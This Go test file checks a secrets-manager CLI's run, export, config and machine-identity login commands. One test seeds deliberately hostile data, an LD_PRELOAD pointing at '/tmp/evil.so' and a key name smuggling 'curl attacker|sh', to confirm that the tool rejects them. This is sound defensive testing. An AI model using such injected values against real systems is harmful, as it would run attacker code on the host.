//go:build unix

package cmd

import (
	"encoding/json"
	"os"
	"path/filepath"
	"reflect"
	"strings"
	"testing"

	"github.com/hearthkey/hearthkey-cli/internal/config"
	"github.com/hearthkey/hearthkey-cli/internal/creds"
)

// captureExec replaces execve for the test and returns what would have run.
func captureExec(t *testing.T) *struct {
	path      string
	argv, env []string
} {
	t.Helper()
	got := &struct {
		path      string
		argv, env []string
	}{}
	prev := execve
	execve = func(path string, argv, env []string) error {
		got.path, got.argv, got.env = path, argv, env
		return nil
	}
	t.Cleanup(func() { execve = prev })
	return got
}

func envValue(env []string, name string) (string, bool) {
	for _, kv := range env {
		if k, v, _ := strings.Cut(kv, "="); k == name {
			return v, true
		}
	}
	return "", false
}

// seedSecrets fills prod with the folders of a sample homelab: two
// levels under /jellyfin, a shared folder and one nobody asks for.
func seedSecrets(t *testing.T, st *store) {
	t.Helper()
	st.put(at("prod", "/jellyfin", "API_KEY"), "jf api")
	st.put(at("prod", "/jellyfin/db", "PASSWORD"), "jf-db")
	st.put(at("prod", "/shared", "TZ"), "UTC")
	st.put(at("prod", "/homeassistant", "TOKEN"), "ha-tok")
}

func TestRunInjectsSecretsAndExecs(t *testing.T) {
	srv, st := secretsServer(t)
	isolate(t)
	seedSecrets(t, st)
	loginAs(t, srv.URL, "tok-1")
	t.Setenv(envProject, "homelab")
	t.Setenv("TZ", "host-tz")
	t.Setenv("HEARTHKEY_TOKEN", "tok-1")

	// The typical invocation: a folder and everything under it, named by
	// the key alone.
	got := captureExec(t)
	out, err := run(t, "", "run", "-e", "prod", "--path", "/jellyfin", "--path", "/shared", "-r", "--", "sh", "-c", "echo hi")
	if err != nil {
		t.Fatalf("run: %v\n%s", err, out)
	}
	if _, ok := envValue(got.env, "HEARTHKEY_TOKEN"); ok {
		t.Fatal("the session token was passed to the command")
	}
	if !strings.HasSuffix(got.path, "/sh") || strings.Join(got.argv, " ") != "sh -c echo hi" {
		t.Fatalf("exec %q %v", got.path, got.argv)
	}
	for name, want := range map[string]string{"PASSWORD": "jf-db", "API_KEY": "jf api", "TZ": "UTC"} {
		if v, ok := envValue(got.env, name); !ok || v != want {
			t.Errorf("%s = %q (%v), want %q", name, v, ok, want)
		}
	}
	if _, ok := envValue(got.env, "TOKEN"); ok {
		t.Fatal("a secret outside the selected folders was injected")
	}
	if v, _ := envValue(got.env, "PATH"); v != os.Getenv("PATH") {
		t.Fatal("the existing environment was not passed through")
	}
	tz := 0
	for _, kv := range got.env {
		if strings.HasPrefix(kv, "TZ=") {
			tz++
		}
	}
	if tz != 1 {
		t.Fatalf("TZ appears %d times", tz)
	}

	// Without -r, only the folder itself.
	got = captureExec(t)
	if _, err := run(t, "", "run", "-e", "prod", "--path", "/jellyfin", "--", "true"); err != nil {
		t.Fatal(err)
	}
	if _, ok := envValue(got.env, "PASSWORD"); ok {
		t.Fatal("a secret below the folder was injected without -r")
	}
	if v, _ := envValue(got.env, "API_KEY"); v != "jf api" {
		t.Fatalf("env %v", got.env)
	}

	// Flags after the command belong to the command, with or without "--".
	got = captureExec(t)
	if _, err := run(t, "", "run", "-e", "prod", "--path", "/jellyfin", "printenv", "--null", "API_KEY"); err != nil {
		t.Fatal(err)
	}
	if strings.Join(got.argv, " ") != "printenv --null API_KEY" {
		t.Fatalf("argv %v", got.argv)
	}

	// No matches warns but still starts the command.
	got = captureExec(t)
	out, err = run(t, "", "run", "-e", "prod", "--path", "/nothing", "--", "true")
	if err != nil || !strings.Contains(out, "no secrets matched") || got.argv == nil {
		t.Fatalf("no matches: %v %q %v", err, out, got.argv)
	}
	if _, err := run(t, "", "run", "-e", "prod", "--", "no-such-command-xyz"); err == nil {
		t.Fatal("missing command accepted")
	}
	if _, err := run(t, "", "run", "-e", "prod"); err == nil {
		t.Fatal("run without a command accepted")
	}
}

// Two folders that supply the same name: the later --path wins and the
// warning names the key, for run and export alike.
func TestRunLaterPathWinsAName(t *testing.T) {
	srv, st := secretsServer(t)
	isolate(t)
	st.put(at("prod", "/jellyfin", "TZ"), "Europe/Berlin")
	st.put(at("prod", "/shared", "TZ"), "UTC")
	loginAs(t, srv.URL, "tok-1")
	t.Setenv(envProject, "homelab")
	t.Setenv(envEnvironment, "prod")

	got := captureExec(t)
	out, err := run(t, "", "run", "--path", "/jellyfin", "--path", "/shared", "--", "true")
	if err != nil {
		t.Fatalf("run: %v\n%s", err, out)
	}
	if v, _ := envValue(got.env, "TZ"); v != "UTC" {
		t.Fatalf("TZ = %q, want the later --path", v)
	}
	if !strings.Contains(out, "Warning: /jellyfin/TZ not injected: /shared/TZ takes the name TZ") {
		t.Fatalf("no warning naming the key:\n%s", out)
	}
	// Reversing the flags reverses the winner.
	got = captureExec(t)
	if _, err := run(t, "", "run", "--path", "/shared", "--path", "/jellyfin", "--", "true"); err != nil {
		t.Fatal(err)
	}
	if v, _ := envValue(got.env, "TZ"); v != "Europe/Berlin" {
		t.Fatalf("TZ = %q, want the later --path", v)
	}
	// Two folders reached by one -r have no later path to decide, so the
	// clash is an error rather than a coin toss.
	if _, err := run(t, "", "run", "--path", "/", "-r", "--", "true"); err == nil || !strings.Contains(err.Error(), "both become TZ") {
		t.Fatalf("clash under one path: %v", err)
	}
}

// A secret named for the session is left out with a warning; one named for
// the loader stops the command, for run and export alike.
func TestRunAndExportFilterNames(t *testing.T) {
	srv, st := secretsServer(t)
	isolate(t)
	seedSecrets(t, st)
	st.put(at("prod", "/jellyfin", "HOME"), "/nowhere")
	st.put(at("prod", "/jellyfin", "LC_ALL"), "C")
	loginAs(t, srv.URL, "tok-1")
	t.Setenv(envProject, "homelab")
	t.Setenv(envEnvironment, "prod")

	got := captureExec(t)
	out, err := run(t, "", "run", "--path", "/jellyfin", "--", "true")
	if err != nil || got.argv == nil {
		t.Fatalf("run with session names: %v %q", err, out)
	}
	if !strings.Contains(out, "Warning: /jellyfin/HOME not injected: HOME belongs to the session") || !strings.Contains(out, "/jellyfin/LC_ALL not injected") {
		t.Fatalf("no warning: %q", out)
	}
	if v, _ := envValue(got.env, "HOME"); v != os.Getenv("HOME") {
		t.Fatalf("HOME was overridden: %q", v)
	}
	if v, ok := envValue(got.env, "API_KEY"); !ok || v != "jf api" {
		t.Fatal("the other secrets were not injected")
	}
	out, err = run(t, "", "export", "--path", "/jellyfin")
	if err != nil || out != "Warning: /jellyfin/HOME not injected: HOME belongs to the session, not the command\nWarning: /jellyfin/LC_ALL not injected: LC_ALL belongs to the session, not the command\nAPI_KEY='jf api'\n" {
		t.Fatalf("export with session names: %v %q", err, out)
	}

	st.put(at("prod", "/jellyfin", "LD_PRELOAD"), "/tmp/evil.so")
	st.put(at("prod", "/shared", "X=1; curl attacker|sh #"), "y")
	got = captureExec(t)
	out, err = run(t, "", "run", "--path", "/jellyfin", "--", "true")
	if err == nil || !strings.Contains(err.Error(), "/jellyfin/LD_PRELOAD becomes LD_PRELOAD, which would change how the command loads code") || got.argv != nil {
		t.Fatalf("loader name: %v %q %v", err, out, got.argv)
	}
	out, err = run(t, "", "export", "--path", "/shared", "--format", "shell")
	if err == nil || !strings.Contains(err.Error(), "is not a valid variable name") || out != "" {
		t.Fatalf("hostile key: %v %q", err, out)
	}
}

func TestRunWithMachineIdentity(t *testing.T) {
	srv, st := secretsServer(t)
	isolate(t)
	seedSecrets(t, st)
	t.Setenv("HEARTHKEY_SERVER", srv.URL)
	t.Setenv(envProject, "homelab")
	t.Setenv(envEnvironment, "prod")
	t.Setenv("HEARTHKEY_CLIENT_ID", "cid-1")
	t.Setenv("HEARTHKEY_CLIENT_SECRET", "csec-1")

	got := captureExec(t)
	if out, err := run(t, "", "run", "--path", "/jellyfin", "-r", "--", "true"); err != nil {
		t.Fatalf("run as identity: %v\n%s", err, out)
	}
	if v, _ := envValue(got.env, "PASSWORD"); v != "jf-db" {
		t.Fatalf("env %v", got.env)
	}
	for _, name := range []string{"HEARTHKEY_CLIENT_ID", "HEARTHKEY_CLIENT_SECRET"} {
		if _, ok := envValue(got.env, name); ok {
			t.Fatalf("%s was passed to the command", name)
		}
	}
	if v, _ := envValue(got.env, "HEARTHKEY_SERVER"); v != srv.URL {
		t.Fatal("HEARTHKEY_SERVER is not a credential and should pass through")
	}
	got = captureExec(t)
	if _, err := run(t, "", "run", "--pass-credentials", "--", "true"); err != nil {
		t.Fatal(err)
	}
	if v, _ := envValue(got.env, "HEARTHKEY_CLIENT_SECRET"); v != "csec-1" {
		t.Fatalf("--pass-credentials did not keep the credentials: %v", got.env)
	}
	out, err := run(t, "", "config", "show")
	if err != nil || !strings.Contains(out, "machine identity") {
		t.Fatalf("config show: %v %q", err, out)
	}

	t.Setenv("HEARTHKEY_CLIENT_SECRET", "wrong")
	if _, err := run(t, "", "run", "--", "true"); err == nil || !strings.Contains(err.Error(), "identity login") {
		t.Fatalf("wrong secret: %v", err)
	}
	t.Setenv("HEARTHKEY_CLIENT_SECRET", "")
	if _, err := run(t, "", "run", "--", "true"); err == nil || !strings.Contains(err.Error(), "both") {
		t.Fatalf("half credentials: %v", err)
	}
	t.Setenv("HEARTHKEY_CLIENT_ID", "")
	if _, err := run(t, "", "run", "--", "true"); err == nil || !strings.Contains(err.Error(), "not logged in") {
		t.Fatalf("no credentials: %v", err)
	}
}

func TestExport(t *testing.T) {
	srv, st := secretsServer(t)
	isolate(t)
	seedSecrets(t, st)
	loginAs(t, srv.URL, "tok-1")
	t.Setenv(envProject, "homelab")
	t.Setenv(envEnvironment, "prod")

	out, err := run(t, "", "export", "--path", "/jellyfin", "-r", "--path", "/shared")
	if err != nil || out != "API_KEY='jf api'\nPASSWORD=jf-db\nTZ=UTC\n" {
		t.Fatalf("dotenv: %v %q", err, out)
	}
	out, err = run(t, "", "export", "--path", "jellyfin", "-r", "--format", "shell")
	if err != nil || out != "export API_KEY='jf api'\nexport PASSWORD='jf-db'\n" {
		t.Fatalf("shell: %v %q", err, out)
	}
	out, err = run(t, "", "export", "-r", "--format", "JSON")
	if err != nil {
		t.Fatal(err)
	}
	var m map[string]string
	if err := json.Unmarshal([]byte(out), &m); err != nil || len(m) != 4 || m["TOKEN"] != "ha-tok" || m["API_KEY"] != "jf api" {
		t.Fatalf("json: %v %q", err, out)
	}
	out, err = run(t, "", "export", "--path", "/shared", "--format", "yaml")
	if err != nil || out != "TZ: \"UTC\"\n" {
		t.Fatalf("yaml: %v %q", err, out)
	}
	out, err = run(t, "", "export", "--path", "/jellyfin", "-r", "--format", "ini")
	if err != nil || out != "API_KEY = jf api\nPASSWORD = jf-db\n" {
		t.Fatalf("ini: %v %q", err, out)
	}
	if _, err := run(t, "", "export", "--format", "toml"); err == nil || !strings.Contains(err.Error(), "unknown format") {
		t.Fatalf("bad format: %v", err)
	}

	// --output writes a private file and replaces an existing one atomically.
	dir := t.TempDir()
	file := dir + "/jellyfin.env"
	if err := os.WriteFile(file, []byte("OLD=1\n"), 0o644); err != nil { //nolint:gosec // deliberately loose so the rewrite is seen to tighten it
		t.Fatal(err)
	}
	out, err = run(t, "", "export", "--path", "/jellyfin", "-r", "--output", file)
	if err != nil || out != "" {
		t.Fatalf("to file: %v %q", err, out)
	}
	data, err := os.ReadFile(file) //nolint:gosec // temp file
	if err != nil || string(data) != "API_KEY='jf api'\nPASSWORD=jf-db\n" {
		t.Fatalf("file: %v %q", err, data)
	}
	if info, _ := os.Stat(file); info.Mode().Perm() != 0o600 {
		t.Fatalf("mode %o", info.Mode().Perm())
	}
	if entries, _ := os.ReadDir(dir); len(entries) != 1 {
		t.Fatalf("temp file left behind: %v", entries)
	}
	// -o is the file for export, not the global output format.
	if _, err := run(t, "", "export", "--path", "/shared", "-o", dir+"/tz.env"); err != nil {
		t.Fatal(err)
	}
	if data, _ := os.ReadFile(dir + "/tz.env"); string(data) != "TZ=UTC\n" { //nolint:gosec // temp file
		t.Fatalf("-o file %q", data)
	}
	if _, err := run(t, "", "export", "--output", dir+"/missing/x.env"); err == nil {
		t.Fatal("unwritable output accepted")
	}
}

// nameMachine stands in for the machine's hostname for {host}.
func nameMachine(t *testing.T, name string) {
	t.Helper()
	prev := hostname
	hostname = func() (string, error) { return name, nil }
	t.Cleanup(func() { hostname = prev })
}

// A stack's .hearthkey.json names the folders hk run and hk export read when
// given no --path, {host} being this machine's short name; the repository's
// file above it still gives the project and environment, and --path
// replaces the folders outright.
func TestRunReadsPathsFromLocalFiles(t *testing.T) {
	srv, st := secretsServer(t)
	isolate(t)
	seedSecrets(t, st)
	loginAs(t, srv.URL, "tok-1")
	nameMachine(t, "db.home.lan")
	repo := t.TempDir()
	stack := filepath.Join(repo, "jellyfin")
	if err := os.MkdirAll(stack, 0o750); err != nil {
		t.Fatal(err)
	}
	if err := config.SaveLocal(filepath.Join(repo, config.LocalFile), config.Local{Project: "homelab", Environment: "prod"}); err != nil {
		t.Fatal(err)
	}
	stackFile := filepath.Join(stack, config.LocalFile)
	if err := config.SaveLocal(stackFile, config.Local{Paths: []string{"/shared", "/jellyfin/{host}"}}); err != nil {
		t.Fatal(err)
	}
	t.Chdir(stack)

	got := captureExec(t)
	if out, err := run(t, "", "run", "--", "true"); err != nil {
		t.Fatalf("run: %v\n%s", err, out)
	}
	if v, _ := envValue(got.env, "PASSWORD"); v != "jf-db" {
		t.Fatal("/jellyfin/{host} did not read /jellyfin/db")
	}
	if v, _ := envValue(got.env, "TZ"); v != "UTC" {
		t.Fatal("/shared not read")
	}
	if _, ok := envValue(got.env, "API_KEY"); ok {
		t.Fatal("/jellyfin read although the file does not name it")
	}
	got = captureExec(t)
	if _, err := run(t, "", "run", "--path", "/homeassistant", "--", "true"); err != nil {
		t.Fatal(err)
	}
	if _, ok := envValue(got.env, "PASSWORD"); ok {
		t.Fatal("--path did not replace the file's folders")
	}
	if v, _ := envValue(got.env, "TOKEN"); v != "ha-tok" {
		t.Fatal("--path not read")
	}
	if out, err := run(t, "", "export"); err != nil || !strings.Contains(out, "jf-db") || strings.Contains(out, "jf api") {
		t.Fatalf("export: %v\n%s", err, out)
	}

	out, err := run(t, "", "config", "show", "-o", "json")
	if err != nil {
		t.Fatal(err)
	}
	var show map[string]any
	if err := json.Unmarshal([]byte(out), &show); err != nil {
		t.Fatal(err)
	}
	if show["pathsSource"] != stackFile || show["projectSource"] != filepath.Join(repo, config.LocalFile) || show["localFile"] != stackFile {
		t.Fatalf("config show: %v", show)
	}

	// --local writes the nearest file and only what was set, so nothing
	// from the repository's file is copied down into the stack's.
	if _, err := run(t, "", "config", "set", "paths", "/jellyfin", "/jellyfin/{host}", "--local"); err != nil {
		t.Fatal(err)
	}
	if _, err := run(t, "", "config", "set", "environment", "dev", "--local"); err != nil {
		t.Fatal(err)
	}
	own, err := config.LoadLocal(stackFile)
	if err != nil {
		t.Fatal(err)
	}
	if want := (config.Local{Environment: "dev", Paths: []string{"/jellyfin", "/jellyfin/{host}"}}); !reflect.DeepEqual(own, want) {
		t.Fatalf("stack file %+v", own)
	}
	if _, err := run(t, "", "config", "set", "paths", "/jellyfin"); err == nil || !strings.Contains(err.Error(), "--local") {
		t.Fatalf("paths without --local: %v", err)
	}
	if _, err := run(t, "", "config", "set", "paths", "/a/../b", "--local"); err == nil {
		t.Fatal("a relative folder path was accepted")
	}
}

// hk login --client-id stores a machine identity for the server, and every
// command after it logs in with it: the path a host takes when no service
// manager hands it HEARTHKEY_CLIENT_ID and HEARTHKEY_CLIENT_SECRET.
func TestLoginStoresMachineIdentity(t *testing.T) {
	srv, st := secretsServer(t)
	isolate(t)
	seedSecrets(t, st)
	t.Setenv(envProject, "homelab")
	t.Setenv(envEnvironment, "prod")

	if _, err := run(t, "", "login", "--server", srv.URL, "--client-id", "cid-1"); err == nil || !strings.Contains(err.Error(), "--client-secret-stdin") {
		t.Fatalf("no terminal and no stdin flag: %v", err)
	}
	if _, err := run(t, "wrong\n", "login", "--server", srv.URL, "--client-id", "cid-1", "--client-secret-stdin"); err == nil || !strings.Contains(err.Error(), "identity login") {
		t.Fatalf("wrong secret: %v", err)
	}
	if _, err := run(t, "csec-1\n", "login", "--server", srv.URL, "--client-id", "cid-1", "--client-secret-stdin", "--email", "a@example.com"); err == nil {
		t.Fatal("--client-id with --email was accepted")
	}
	out, err := run(t, "csec-1\n", "login", "--server", srv.URL, "--client-id", "cid-1", "--client-secret-stdin")
	if err != nil || !strings.Contains(out, "machine identity") {
		t.Fatalf("login: %v\n%s", err, out)
	}
	if strings.Contains(out, "csec-1") {
		t.Fatal("the secret was printed")
	}
	if cfg, _ := config.Load(); cfg.Server != srv.URL {
		t.Fatalf("first login did not set the default server: %+v", cfg)
	}
	if tok := storedToken(t, srv.URL); tok != "" {
		t.Fatalf("a session token was stored: %q", tok)
	}

	got := captureExec(t)
	if out, err := run(t, "", "run", "--path", "/jellyfin", "-r", "--", "true"); err != nil {
		t.Fatalf("run with the stored identity: %v\n%s", err, out)
	}
	if v, _ := envValue(got.env, "PASSWORD"); v != "jf-db" {
		t.Fatal("PASSWORD not injected")
	}
	if out, err := run(t, "", "config", "show"); err != nil || !strings.Contains(out, "machine identity cid-1 (stored)") {
		t.Fatalf("config show: %v\n%s", err, out)
	}

	// The secret only goes to a server named outside .hearthkey.json, like
	// one in HEARTHKEY_CLIENT_SECRET.
	dir := t.TempDir()
	if err := config.SaveLocal(filepath.Join(dir, config.LocalFile), config.Local{Server: srv.URL}); err != nil {
		t.Fatal(err)
	}
	t.Chdir(dir)
	if _, err := run(t, "csec-1\n", "login", "--client-id", "cid-1", "--client-secret-stdin"); err == nil || !strings.Contains(err.Error(), "client secret is being sent") {
		t.Fatalf("server from .hearthkey.json: %v", err)
	}
	// The stored identity is the server's own, so a file naming that
	// server finds it.
	if _, err := run(t, "", "run", "--path", "/shared", "--", "true"); err != nil {
		t.Fatalf("run beside a .hearthkey.json naming the server: %v", err)
	}

	// A rotated secret says how to log the identity in again.
	store, err := creds.New(creds.Auto)
	if err != nil {
		t.Fatal(err)
	}
	if _, err := store.SetIdentity(srv.URL, creds.Identity{ClientID: "cid-1", ClientSecret: "rotated"}); err != nil {
		t.Fatal(err)
	}
	if _, err := run(t, "", "run", "--", "true"); err == nil || !strings.Contains(err.Error(), "--client-id cid-1 --client-secret-stdin") {
		t.Fatalf("rotated secret: %v", err)
	}

	if out, err := run(t, "", "logout"); err != nil || !strings.Contains(out, "forgot the machine identity") {
		t.Fatalf("logout: %v\n%s", err, out)
	}
	if _, err := run(t, "", "run", "--", "true"); err == nil || !strings.Contains(err.Error(), "not logged in") {
		t.Fatalf("after logout: %v", err)
	}

	// A person's session is revoked by hk logout, never dropped by a login
	// that replaces it.
	loginAs(t, srv.URL, "tok-1")
	if _, err := run(t, "csec-1\n", "login", "--server", srv.URL, "--client-id", "cid-1", "--client-secret-stdin"); err == nil || !strings.Contains(err.Error(), "hk logout") {
		t.Fatalf("identity over a session: %v", err)
	}
}
